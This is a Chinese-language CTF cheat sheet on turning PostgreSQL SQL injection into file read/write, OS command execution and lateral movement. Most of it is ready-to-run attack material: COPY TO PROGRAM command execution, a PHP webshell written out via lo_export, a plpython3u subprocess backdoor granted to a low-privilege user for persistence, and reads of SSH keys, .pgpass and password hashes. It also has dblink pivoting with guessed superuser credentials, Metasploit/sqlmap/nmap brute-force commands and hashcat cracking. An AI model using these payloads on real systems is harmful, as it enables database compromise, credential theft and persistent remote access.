---
title: "CTF Web - PostgreSQL COPY PROGRAM 与扩展注入"
categories: ["web"]
topics:
  - "COPY ... FROM/TO PROGRAM 的权限门与语句形态"
  - "lo_import/lo_export 大对象读写与服务器文件函数"
  - "CREATE EXTENSION、dblink 与 postgres_fdw 横向"
  - "CREATE FUNCTION 编译 UDF 与 plpython3u 后门"
  - "PostgreSQL 角色权限判定与失败分支"
signals:
  - "报错原文 must be superuser or a member of the pg_execute_server_program role"
  - "报错原文 invalid input syntax for type integer 且参数带 ::int 造型"
  - "UNION 注入点可用 pg_sleep(5) 造成稳定 5 秒延迟"
  - "错误页出现 syntax error at or near \"LIMIT\" 或 pg_query/PDOStatement 堆栈"
  - "可读到 pg_read_file('/etc/passwd') 返回的 root:x:0:0 行"
  - "开放 5432 端口或错误页显示 PostgreSQL 版本横幅"
  - "current_setting('is_superuser') 返回 on"
load_when: "目标出现 PostgreSQL 报错、可堆叠注入，或需要把 SQLi 升级为服务器文件读写与 OS 命令执行时加载本文"
---

# CTF Web - PostgreSQL COPY PROGRAM 与扩展注入

> **适用版本**：PostgreSQL 9.3–17（COPY ... PROGRAM 自 9.3 提供；pg_read_server_files/pg_write_server_files/pg_execute_server_program 预定义角色自 11 提供；trusted extension 自 13 提供）
> **最后更新**：2026-12-13
> **覆盖**：COPY PROGRAM 权限门、大对象读写链、服务端文件函数枚举、扩展与 dblink/postgres_fdw 横向、C/plpython3u UDF、角色权限判定
> **参考**：PostgreSQL 官方文档 COPY、Large Objects、Server Administration Functions、CREATE FUNCTION、dblink，sqlmap

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到 `ERROR: syntax error at or near "LIMIT"` 或 `at or near ")"`，说明目标极可能是 PostgreSQL——MySQL 的同类错误措辞是 `You have an error in your SQL syntax`。
- 看到 `invalid input syntax for type integer: "1'"`，说明参数被当作整型比较，且 DBMS 是 PostgreSQL（这是最快的指纹）。
- 看到 `must be superuser or a member of the pg_execute_server_program role`，说明已经在 PostgreSQL 11+ 上触达 COPY PROGRAM，且当前角色没有该能力。
- 看到 `must be superuser to COPY to or from a file`，说明版本在 9.x–10，权限模型还没有拆成预定义角色。
- 看到 `pg_query()`、`PDOStatement::execute()`、`libpq` 字样出现在堆栈里，说明后端是 PHP/Python 直连 PostgreSQL，通常支持多语句。
- 看到 `pg_sleep(5)` 造成稳定 5 秒延迟而 `sleep(5)` 无效果，说明 PostgreSQL 且注入点处于可执行子查询的上下文。
- 看到 `permission denied for language c`，说明对方是 PostgreSQL 且当前角色无权创建 C 函数——这是「有 SQLi 但提权未完成」的典型中间态。
- 看到错误里出现 `relation "pg_catalog.pg_..." does not exist` 或能查 `pg_roles`，说明可以读系统目录，具备继续枚举的条件。
- 看到响应头 `Server: ...` 配合 5432 端口开放与 `pg_hba.conf` 的 trust 认证，说明可能可以直连数据库，绕过 Web 层。
- 看到应用报错包含 `COPY` 关键字或 `lo_import`，说明开发者自己就在用服务端文件函数，攻击面直接打开。

判读之后按下表决定下一步：

- 看到分号 `;` 后续语句被执行（`;SELECT 1` 不报错）→ 走堆叠路线，直接试 `COPY ... TO PROGRAM`。
- 看到分号被过滤但 UNION 可用 → 走函数调用路线，`UNION SELECT pg_read_file(...)` 不需要堆叠。
- 看到无回显但时间差稳定 → 走布尔/时间盲注，用 `pg_sleep` 配合 `CASE WHEN`。
- 看到 `current_setting('is_superuser')` 为 `off` → 立刻测三个预定义角色，别浪费时间在 COPY PROGRAM 上反复试错。
- 看到三个预定义角色全为 false → 转向 dblink 弱口令、SECURITY DEFINER 函数、`.pgpass` 文件读取。
- 看到 `CREATE EXTENSION` 对 `pgcrypto` 成功但对 `dblink` 失败 → 说明是 13+ 的 trusted extension，只能拿到扩展能力，拿不到 OS 执行。
- 看到 `lo_export` 返回成功但 HTTP 访问 404 → 不是写入失败，而是落点不在 web 根，回到 `pg_ls_dir` 重新枚举。
- 看到 `pg_read_file` 返回空字符串而不是报错 → 文件存在但被容器挂载/SELinux 屏蔽，换 `/proc/1/environ` 或 `/etc/hostname` 验证读能力。

### 补测顺序（按序执行，命中即止）

1. `SELECT version(), current_user, current_setting('is_superuser');` 一次拿全版本与身份。
2. `SELECT pg_has_role('pg_execute_server_program','member'), pg_has_role('pg_read_server_files','member'), pg_has_role('pg_write_server_files','member');` 三权分立一次判定。
3. `SELECT pg_ls_dir('/'), pg_read_file('/etc/hostname');` 验证读能力与可见文件系统范围。
4. `COPY (SELECT '') TO PROGRAM 'id';` 验证执行能力（失败即得到精确报错文本）。
5. `SELECT * FROM pg_available_extensions WHERE name IN ('dblink','postgres_fdw','plpython3u','file_fdw');` 判断还有哪些扩展面。
6. `SELECT setting FROM pg_settings WHERE name IN ('data_directory','config_file','hba_file');` 定位配置与密钥所在目录。

## 核心知识点

### COPY ... FROM/TO PROGRAM 的权限门与语句形态

- `COPY ... FROM PROGRAM 'cmd'` 自 9.3 起可用，执行者是数据库服务进程，OS 用户是 `postgres`（或安装时的服务账户），与数据库会话用户无关。
- 11+ 把权限拆成预定义角色 `pg_execute_server_program`；9.x–10 只有超级用户一条路，没有中间态。
- 两个方向的语义不同：`FROM PROGRAM` 把命令 stdout 当 COPY 文本流解析进表；`TO PROGRAM` 把查询结果写进命令 stdin，命令可以完全不读 stdin。
- 无回显时用 `COPY (SELECT '') TO PROGRAM 'id > /tmp/o'` 把结果落盘，再用 `pg_read_file('/tmp/o')` 读回，这是最稳的两段式。
- 命令经 `/bin/sh -c` 执行（Linux），`;`、`$()`、反引号、管道全部可用；Windows 实例走 `cmd.exe /c`，语法要相应调整。
- 命令不存在或非零退出时整条语句失败，报 `ERROR: program "..." failed` 并附 `DETAIL: child process exited with exit code 127`，127 是命令未找到。
- `FROM PROGRAM` 的输出必须能按目标表列类型解析，混入非数字字符会报 `invalid input syntax`，用 `COPY t(x text)` 可以吃下任意文本。
- COPY 可以出现在显式事务里，但一旦失败整个事务进入 aborted 状态，后续语句被静默忽略——利用时优先单条自动提交。
- `psql` 的 `\copy` 是客户端实现，不经过服务端权限判定，不能用它来验证服务端 PROGRAM 能力。
- 报错文本本身是信息源：把不同 payload 的报错收集起来，可以反推版本、角色、`pg_hba.conf` 规则。

```sql
-- 三段式：先看权限，再执行，最后读回
SELECT current_setting('is_superuser');
COPY (SELECT '') TO PROGRAM 'id > /tmp/pg_o.txt';
SELECT pg_read_file('/tmp/pg_o.txt');
-- 有表写权限时，直接把命令输出变成表行
CREATE TABLE IF NOT EXISTS t(x text);
COPY t FROM PROGRAM 'cat /flag';
SELECT * FROM t;
-- 盲场景：用退出码做布尔位
COPY (SELECT '') TO PROGRAM 'test -r /flag';
```

### 服务端文件读取函数族

- `pg_read_file(path[, offset, length])` 返回 text，按数据库编码解码；需要超级用户或 `pg_read_server_files`。
- `pg_read_binary_file(path)` 返回 bytea，读二进制（密钥、ELF、sqlite）必须用它，否则编码错误会让内容残缺。
- `pg_ls_dir(path[, missing_ok, include_dot_dirs])` 返回 setof text，是目录枚举的主力，比盲猜路径高效得多。
- `pg_stat_file(path)` 返回 size/access/mtime/isdir 等字段，用来做「文件是否存在」的侧信道，也可以在读之前确认大小。
- 这些函数以 postgres OS 用户的权限读文件，不受 `data_directory` 限制，`/etc/passwd`、`~/.ssh/id_rsa`、`/proc/self/environ` 都可尝试。
- 大文件用 offset/length 分段读，单次响应过长会触发网关超时或被截断；先 `pg_stat_file` 拿 size 再规划分段。
- `pg_ls_dir` 是 setof，不能直接塞进标量位置，报 `set-valued function called in context that cannot accept a set` 时改用 `array_to_string(pg_ls_dir('.'),',')`。
- 无 UNION 回显时可以把结果物化成表：`CREATE TABLE x AS SELECT pg_read_file('/etc/passwd')`，再用盲注逐字符读。
- 布尔化技巧：`(SELECT length(pg_read_file('/etc/passwd'))>0)` 直接变成 0/1，适合布尔盲注。
- `pg_read_file` 在部分托管实例（RDS/Cloud SQL）被限制为只能读 data 目录，报错为 `absolute path not allowed`。

```sql
SELECT pg_ls_dir('/var/www/html');
SELECT pg_read_file('/var/www/html/index.php');
SELECT pg_stat_file('/etc/passwd');
SELECT convert_from(pg_read_binary_file('/var/lib/postgresql/.ssh/id_rsa'),'UTF8');
SELECT array_to_string(pg_ls_dir('/'),',');
```

### 大对象（large object）读写链

- `lo_import('/etc/passwd')` 把服务端文件导入 `pg_largeobject` 并返回 oid；需要超级用户或 `pg_read_server_files`。
- `lo_export(oid,'/path')` 把大对象原样写回服务端文件系统；需要超级用户或 `pg_write_server_files`。
- 读内容：`lo_open(oid, 262144)` 得文件描述符（262144 = INV_READ），`loread(fd, n)` 取字节，`convert_from(...,'UTF8')` 转文本。
- 写任意字节：`lo_create(oid)` → `lo_open(oid, 131072)`（INV_WRITE）→ `lowrite(fd, convert_to(payload,'UTF8'))` → `lo_export`。
- 二进制 payload 用 `decode(base64,'base64')` 生成 bytea，避开 SQL 字符串里的转义与空字节问题。
- `lo_export` 是 PG 里少数能原样写二进制的原生入口，落 .so、webshell、cron 文件都靠它；`COPY ... TO` 是文本格式，不能替代。
- oid 可以自选，`lo_create(99999)` 指定后便于后续引用，不用去查 `pg_largeobject_metadata`。
- oid 已存在时 `lo_create` 报 `duplicate key value violates unique constraint`，改用 `lo_unlink` 清掉再建。
- 写出的文件属主是 postgres、权限受 umask 影响，落 web 目录前先确认目录对该用户可写。
- 客户端 libpq 的 `lo_import` 同名但操作客户端本地文件，与服务端 SQL 函数完全是两回事。

```sql
-- 读文件
SELECT convert_from(loread(lo_open(lo_import('/etc/passwd'),262144),65536),'UTF8');
-- 写 webshell：先建 oid，再写字节，最后导出
SELECT lo_create(99999);
SELECT lowrite(lo_open(99999,131072), convert_to('<?php system($_GET[0]);?>','UTF8'));
SELECT lo_export(99999,'/var/www/html/s.php');
-- 远程路径不可写时，退到 /tmp 配合 LFI 包含
SELECT lo_export(99999,'/tmp/s.php');
```

### CREATE EXTENSION、dblink 与 postgres_fdw 横向

- `CREATE EXTENSION` 默认要超级用户；13+ 起标记为 trusted 的扩展（pgcrypto、hstore、ltree、pg_trgm、citext、tablefunc 等）允许具备数据库 CREATE 权限的普通用户安装。
- `dblink`、`postgres_fdw`、`plpython3u`、`file_fdw` 都不是 trusted，普通用户装不了——看到这四者能装，基本等于已经是超级用户。
- `dblink('connstr','sql')` 的 connstr 可内嵌 `user=`/`password=`，因此能在库内横向到同实例的其他库、或跳到其他实例。
- 典型提权：应用账号只有低权，但 `dblink` 里存的连接串是 `user=postgres password=...`（备份脚本、ETL 任务常见），直接借高权身份执行。
- `dblink_exec` 只返回受影响行数，`dblink` 要求远端查询返回行集，写 `COPY` 这类无结果语句要用 `dblink_exec` 或 `SELECT * FROM dblink(...)` 包一层。
- `postgres_fdw` 的 `CREATE SERVER`/`CREATE USER MAPPING` 要超级用户；可以用 `IMPORT FOREIGN SCHEMA` 批量把远端表映射进来。
- 用 postgres_fdw 读 `pg_catalog.pg_authid` 这类本地不可读的系统表，是跨实例绕过权限限制的常见手法。
- `file_fdw` 把服务端文件当表读：`CREATE FOREIGN TABLE ft(x text) SERVER fs OPTIONS (filename '/etc/passwd')`，等价于 `pg_read_file` 的表形式。
- `adminpack` 提供 `pg_file_write`/`pg_file_rename`/`pg_file_unlink`，仅超级用户，是 PG 里少见的原生写文件扩展。
- 枚举扩展：`SELECT name, default_version, installed_version FROM pg_available_extensions;`，`pg_extension` 看已装的。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 可堆叠且是超级用户 | `is_superuser=on` 且 COPY 不报错 | 直接 `COPY ... TO PROGRAM`，落 /tmp 再读回 |
| 可堆叠但非超级用户 | 报 pg_execute_server_program 权限错 | 测 `pg_read_server_files`，转文件读取 |
| 只有 UNION 回显 | 列数已知、报错可见 | `UNION SELECT pg_read_file(...)` 免堆叠 |
| 只有时间差 | `pg_sleep` 稳定生效 | `CASE WHEN ... THEN pg_sleep(3) END` 布尔化 |
| 能建扩展 | `CREATE EXTENSION pgcrypto` 成功 | 确认 13+ trusted，继续试 dblink（应失败） |
| 有 dblink 且有连接串 | `dblink('host=...','select current_user')` 返回 postgres | 借高权身份执行，完成横向 |

### CREATE FUNCTION：C UDF 与 plpython3u 后门

- C 函数声明：`CREATE FUNCTION f(text) RETURNS int AS '/abs/libx.so','sym' LANGUAGE C STRICT;`，语言 `c` 是 untrusted，默认不授予 public。
- 普通用户创建 C 函数报 `permission denied for language c`，这是权限门而不是语法错，别改语法反复试。
- 前置条件是把 .so 落到服务端：有 `pg_write_server_files` 就用 `lo_export`，有文件写就 `COPY ... TO`（仅文本），否则先拿 webshell 再落地。
- .so 必须与目标 PG 的 ABI 匹配（用 PGXS 编译，含 `PG_MODULE_MAGIC`），版本错配报 `incompatible library ... version mismatch`。
- `plpython3u` 是另一条更省事的路：`CREATE EXTENSION plpython3u;`（要超级用户）之后，函数体里的 Python 以 postgres 身份运行。
- `plperlu` 同理；`plperl` 是 trusted 的，受 `plperl.on_init` 与 `Safe`  compartment 限制，不能随手 `system()`。
- 已创建的 UDF 可以 `GRANT EXECUTE ON FUNCTION px(text) TO app_user;`，普通用户随后调用即继承 postgres 权限，是最稳的权限维持。
- `LANGUAGE sql` 的函数不能执行 OS 命令，但可以包一层 `SECURITY DEFINER` 去调用高权函数，形成「低权入口 + 高权执行」。
- `SECURITY DEFINER` 函数以 owner 身份运行，若内部有未限定 schema 的调用，配合可控 `search_path` 可以劫持（`pg_temp` 优先）。
- 语言清单：`SELECT lanname, lanpltrusted FROM pg_language;`，`lanpltrusted=false` 即 untrusted，是提权面。

```sql
CREATE EXTENSION IF NOT EXISTS plpython3u;
CREATE OR REPLACE FUNCTION px(cmd text) RETURNS text AS $$
  import subprocess
  return subprocess.check_output(cmd, shell=True).decode('utf-8','ignore')
$$ LANGUAGE plpython3u;
SELECT px('id');
GRANT EXECUTE ON FUNCTION px(text) TO app_user;
```

### 权限判定与角色模型

- `SELECT current_setting('is_superuser');` 返回 `on/off`，是最快的一条判定，不需要任何额外权限。
- `SELECT current_user, session_user;` 区分「当前执行角色」与「登录角色」——SECURITY DEFINER 会让两者不同，这是判断是否已被提权的关键。
- `pg_roles` 对所有人可见：`rolsuper`、`rolcreaterole`、`rolcreatedb`、`rolbypassrls`、`rolreplication` 逐个看。
- `pg_has_role('pg_execute_server_program','member')` 是 11+ 最精确的 COPY PROGRAM 判据，同法测两个文件角色。
- `has_function_privilege('pg_read_file(text)','execute')` 精确到函数签名，重载要写全参数类型，写错会报 `function does not exist`。
- `pg_settings` 里的 `data_directory`、`config_file`、`hba_file`、`ssl_key_file` 是定位配置与私钥的入口，全部对普通用户可读。
- `pg_authid` 只有超级用户可读（含口令哈希），`pg_shadow` 同受限；`pg_roles` 人人都能看但不含哈希。
- `pg_user` 的 `usesuper` 是旧式视图，写兼容脚本时仍可用，新代码优先 `pg_roles`。
- `pg_read_all_settings`、`pg_read_all_stats`、`pg_monitor` 这类角色给的是元数据可见性，不等于文件读取能力，别混淆。
- `SET ROLE` 只能在已有成员关系的角色间切换，`SET SESSION AUTHORIZATION` 需要超级用户，两者报错文本不同，可用来反推当前权限层级。

## 攻击链与解题流程

### Step 1 确认 DBMS 与注入形态

**目的**：先确定是不是 PostgreSQL、能不能堆叠、有没有回显，这决定后面所有路线。

**命令**：`' UNION SELECT null,version(),current_user-- -` 与 `';SELECT 1-- -` 各打一次，观察列数报错与分号是否被执行。

**失败分支**：UNION 报列数不符就先 `ORDER BY n` 二分定位列数；分号被过滤则放弃堆叠，直接进 Step 3 的无堆叠函数路线；连报错都被吞掉就转时间盲注 `'||pg_sleep(3)||'`。

### Step 2 判定权限，选择提权门

**目的**：把「能读文件」「能写文件」「能执行程序」三种能力分开确认，避免在无权限的方向上反复试错。

**命令**：`SELECT current_setting('is_superuser'), pg_has_role('pg_execute_server_program','member'), pg_has_role('pg_read_server_files','member'), pg_has_role('pg_write_server_files','member');`

**失败分支**：四个值全为 false 时不要停，继续 `SELECT * FROM pg_available_extensions` 找 trusted 扩展，并用 `pg_read_file('/var/lib/postgresql/.pgpass')` 之类找高权凭据；函数名被 WAF 拦就用 `chr(112)||chr(103)||...` 拼接后再 `EXECUTE`（若在 plpgsql 上下文）。

### Step 3 读文件定位 web 根、配置与 flag

**目的**：拿到可写落点与目标文件路径，为 Step 4 做准备。

**命令**：`SELECT pg_ls_dir('/var/www/html');` → `SELECT pg_read_file('/var/www/html/index.php');` → `SELECT pg_read_file('/flag');`

**失败分支**：路径猜错就 `pg_ls_dir('/')` 逐层下钻；`pg_read_file` 被禁就改 `lo_import` + `loread`；连 lo 都被禁就 `SELECT setting FROM pg_settings WHERE name='data_directory'`，从 data 目录里的 `pg_hba.conf`、`postgresql.conf` 找线索（含明文连接串与 listen_addresses）。

### Step 4 落地写入或直接执行命令

**目的**：把文件读取能力升级为命令执行或 webshell。

**命令**：

```sql
-- 路线 A：有 pg_execute_server_program
COPY (SELECT '') TO PROGRAM 'id > /tmp/pg_o.txt';
SELECT pg_read_file('/tmp/pg_o.txt');
-- 路线 B：只有写文件权限，落 webshell
SELECT lo_create(99999);
SELECT lowrite(lo_open(99999,131072), convert_to('<?php system($_GET[0]);?>','UTF8'));
SELECT lo_export(99999,'/var/www/html/s.php');
```

**失败分支**：PROGRAM 报权限错就确认是否只差 `pg_write_server_files`，转而走 lo_export + LFI；写目录不可写就换 `/tmp`、`/dev/shm`，或写 `~/.ssh/authorized_keys`、`crontab`（需对应 OS 权限）；二进制落地失败就检查 umask 与 SELinux context（`pg_read_file('/proc/self/attr/current')` 可看）。

### Step 5 横向与维持

**目的**：从单库权限扩到实例级或其他主机，避免只拿到一个 flag。

**命令**：`SELECT dblink_connect('h','host=127.0.0.1 port=5432 dbname=postgres user=postgres password=<猜>'); SELECT * FROM dblink('h','select current_user,version()') AS t(u text,v text);`

**失败分支**：dblink 未安装就试 `postgres_fdw`；两者都没有就用 Step 3 读到的 `.pgpass`、`primary_conninfo`、备份脚本里的连接串从 OS 层直连；仍不通就转写 `authorized_keys` 或 cron，做持久化而非即时横向。

## 常见变体与绕过

- **COPY FROM PROGRAM 落表**：命令 stdout 直接变成表行，适合已有 CREATE/INSERT 权限的注入点；判据是 `SELECT * FROM t` 返回 `uid=0(root)` 而不是 `COPY 1` 计数。
- **lo_export 二进制落地**：绕开 COPY 的文本转义限制，原样写 .so/webshell；判据是落盘文件头为 `ELF` 或 `<?php`，而不是 `\x7fELF` 这样的转义串。
- **pg_stat_file 存在性侧信道**：用返回字段与报错差异判断文件是否存在；判据是存在时返回 `(size) = 1234`，不存在时报 `could not stat file`。
- **pg_read_file 分段读取**：offset/length 重载绕开响应长度限制；判据是两段拼接后总长度等于 `pg_stat_file` 报的 size。
- **trusted extension 绕过超级用户门**：13+ 普通用户可装 pgcrypto 等；判据是 `CREATE EXTENSION pgcrypto` 成功而 `CREATE EXTENSION dblink` 报 `permission denied`。
- **dblink 自连提权**：用连接串里的高权凭据连同一实例；判据是 `dblink('...','select current_user')` 返回 `postgres`，而当前账号是 `app`。
- **plpython3u 后门函数**：创建后 GRANT 给低权账号长期可用；判据是低权连接直接 `SELECT px('id')` 成功且 `current_user` 仍显示低权。
- **SECURITY DEFINER + search_path 劫持**：替换函数内部未限定 schema 的对象引用；判据是同一条调用在不同 `search_path` 下返回不同结果。
- **COPY TO PROGRAM 盲外带**：把查询结果拼进 `curl`/`psql` 命令直接外发；判据是外带服务器收到含库名或口令哈希的请求，且本地无需回显。
- **file_fdw 表化读文件**：`CREATE FOREIGN TABLE ... OPTIONS (filename ...)` 等价 `pg_read_file`；判据是 `SELECT * FROM ft` 返回文件内容而非关系不存在错误。

## 工具与脚本模板

- `psql "postgresql://u:p@host:5432/db" -Atc "SELECT version();"`：URI 连接串直连，最快验证 trust/弱口令与版本。
- `psql -h host -U postgres -d postgres -Atc "<sql>"`：`-A -t` 去掉对齐与表头，便于脚本解析盲注结果。
- `nmap -p 5432 -sV --script pgsql-brute <host>`：端口、版本与弱口令一起拿，判断能否绕过 Web 层。
- `sqlmap -r req.txt -p id --dbms=postgresql --level 5 --risk 3`：显式指定 DBMS，减少指纹误判。
- `sqlmap -r req.txt -p id --sql-shell`：交互式执行任意 SQL，支持堆叠时可直接发 COPY 语句。
- `sqlmap --file-read=/etc/passwd --file-write=./s.php --file-dest=/var/www/html/s.php`：底层走 `pg_read_file` 与 `lo_export`，是最省事的验证。
- `sqlmap --os-shell`：需要超级用户，底层落地 `COPY ... FROM PROGRAM`，失败时会给出版本或权限提示。
- `msfconsole -q -x "use auxiliary/admin/postgres/postgres_sql; set RHOSTS <host>; run"`：批量拉取库信息与哈希。
- `msfconsole -q -x "use exploit/multi/postgres/postgres_copy_from_program_cmd_exec; set RHOSTS <host>; run"`：现成的 COPY PROGRAM 利用模块，先确认权限再跑。
- `pgcli "postgresql://u:p@host/db"`：交互式补全，适合大量 `\d`、`\df` 枚举时手工翻。
- `hashcat -m 12 pg_authid.txt rockyou.txt`：对 `pg_authid.rolpassword` 的 md5 格式做离线爆破。
- `curl -s "http://t/?id=1;COPY+(SELECT+'')+TO+PROGRAM+'id'--"`：URL 编码直接投递堆叠语句，省去写脚本。
- `docker run --rm -e POSTGRES_HOST_AUTH_METHOD=trust -p 5432:5432 postgres:16`：本地复现环境，验证报错文本与权限边界。

```python
#!/usr/bin/env python3
# 依赖: pip install psycopg2-binary
import psycopg2, sys
DSN = sys.argv[1]  # postgresql://user:pass@host:5432/db
def q(cur, sql):
    cur.execute(sql)
    return cur.fetchall() if cur.description else "ok"
conn = psycopg2.connect(DSN); conn.autocommit = True
cur = conn.cursor()
print(q(cur, "select current_user, current_setting('is_superuser'), version()"))
print(q(cur, "select pg_has_role('pg_execute_server_program','member'),"
            " pg_has_role('pg_read_server_files','member')"))
try:
    print(q(cur, "select pg_read_file('/etc/passwd')"))
except Exception as e:
    print("[read fail]", e)
try:
    q(cur, "COPY (SELECT '') TO PROGRAM 'id > /tmp/pg_o.txt'")
    print(q(cur, "select pg_read_file('/tmp/pg_o.txt')"))
except Exception as e:
    print("[exec fail]", e)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| COPY 报 `program "..." failed`、`exit code 127` | 目标容器里没这个命令，PATH 也与预期不同 | 用绝对路径 `/bin/cat`、`/usr/bin/id`，先 `pg_read_file('/etc/os-release')` 判断发行版 |
| `pg_read_file('/etc/passwd')` 返回空串 | 文件被容器挂载屏蔽或 SELinux 拒绝，不是语法错 | 先 `pg_stat_file` 确认 size，再换 `/etc/hostname`、`/proc/1/environ` 验证读能力 |
| `lo_export` 返回成功但 webshell 404 | 写到非 web 根，或目录对 postgres 不可写 | `pg_ls_dir` 枚举站点目录，`pg_stat_file` 比对 mtime，确认落点 |
| UNION 里调用 `pg_ls_dir` 报 set-valued 错误 | 把返回 setof 的函数当标量用 | 改 `array_to_string(pg_ls_dir('.'),',')`，或改走堆叠 |
| `pg_sleep` 无延迟但语句不报错 | 注入点不在可执行子查询上下文，或连接池复用掩盖耗时 | 用 `generate_series(1,1000000)` 制造 CPU 延迟，或换带 `CASE WHEN` 的布尔化 |
| `CREATE EXTENSION plpython3u` 报 not available | 服务端未安装该扩展包 | 改走 C UDF，或 `SELECT * FROM pg_available_extensions` 看还有哪些可用 |
| 写 .so 后 `CREATE FUNCTION` 报 version mismatch | .so 与目标 PG 主版本/ABI 不匹配 | 用 `pg_config --version` 对齐后重编，或换成 plpython3u 路线 |
| `dblink_connect` 报 could not establish connection | 目标未监听、`pg_hba.conf` 拒绝或密码错 | 换 `host=/var/run/postgresql` 走 unix socket，或先在本机 psql 验证同一连接串 |

- 验证：`SELECT current_setting('is_superuser')` 返回 `on` 且 `COPY (SELECT '') TO PROGRAM 'id'` 不报权限错，才算真正拿到 OS 执行。
- 验证：`SELECT (pg_stat_file('/tmp/pg_o.txt')).size` 与命令输出字节数一致，才算写入成功，而不是只拿到 COPY 计数。
- 验证：`pg_ls_dir` 列出的目录与 HTTP 访问路径能对应上（用 `pg_stat_file` 的 mtime 对比访问时间），才算落点正确。
- 验证：`SELECT lanname FROM pg_language WHERE lanpltrusted=false` 含 `plpython3u`，且 `CREATE FUNCTION ... LANGUAGE plpython3u` 成功，才算 UDF 路线可用。
- 验证：`SELECT * FROM dblink('h','select current_user') AS t(u text)` 返回的账号权限高于当前账号，才算横向提权成立。

## 进阶方向

- 用 docker 起 9.6/11/13/16/17 五个版本，对同一句 `COPY (SELECT '') TO PROGRAM 'id'` 记录报错文本与所需角色，建立「版本—报错—权限」对照表。
- 验证 COPY PROGRAM 的解释器：执行 `echo $0` 判断是 `sh` 还是 `bash`，据此决定能用 `$()`、`<<<` 还是只能用管道。
- 测试 `pg_read_file` 对符号链接与 `/proc/self/root/...` 的可见范围，产出「容器内可见文件」清单，作为路径字典。
- 构造 SECURITY DEFINER + `search_path` 劫持的稳定链，验证 12+ 上能否通过 `pg_temp` 抢占内部对象。
- 对比 `pg_read_server_files` 与 `pg_write_server_files` 的精确边界（每个函数受哪个角色控制），做一张能力矩阵。
- 研究 `log_statement=all` 与 WAL 中 COPY 语句的留存形态，反向写检测规则（语句长度、PROGRAM 关键字、非业务时段）。
- 分析托管 PG（RDS、Cloud SQL）里被禁用的函数与角色，验证 `pg_read_file` 是否只剩 data 目录内可读。
- 研究 `pg_largeobject` 的触发与 vacuum 行为，判断写入的大对象能否在清理后仍被恢复（取证视角）。

## 参考来源

- PostgreSQL 官方文档：COPY — https://www.postgresql.org/docs/current/sql-copy.html （访问于 2026-12-13）
- PostgreSQL 官方文档：Large Objects（lo_import/lo_export/loread） — https://www.postgresql.org/docs/current/lo-interfaces.html （访问于 2026-12-13）
- PostgreSQL 官方文档：Server Administration Functions（pg_read_file/pg_ls_dir/pg_stat_file） — https://www.postgresql.org/docs/current/functions-admin.html （访问于 2026-12-13）
- PostgreSQL 官方文档：CREATE FUNCTION — https://www.postgresql.org/docs/current/sql-createfunction.html （访问于 2026-12-13）
- PostgreSQL 官方文档：dblink — https://www.postgresql.org/docs/current/dblink.html （访问于 2026-12-13）
- PostgreSQL 官方文档：postgres_fdw — https://www.postgresql.org/docs/current/postgres-fdw.html （访问于 2026-12-13）
- PostgreSQL 官方文档：Predefined Roles — https://www.postgresql.org/docs/current/predefined-roles.html （访问于 2026-12-13）
- sqlmap 项目仓库 — https://github.com/sqlmapproject/sqlmap （访问于 2026-12-13）
- PortSwigger Web Security Academy：SQL Injection — https://portswigger.net/web-security/sql-injection （访问于 2026-12-13）
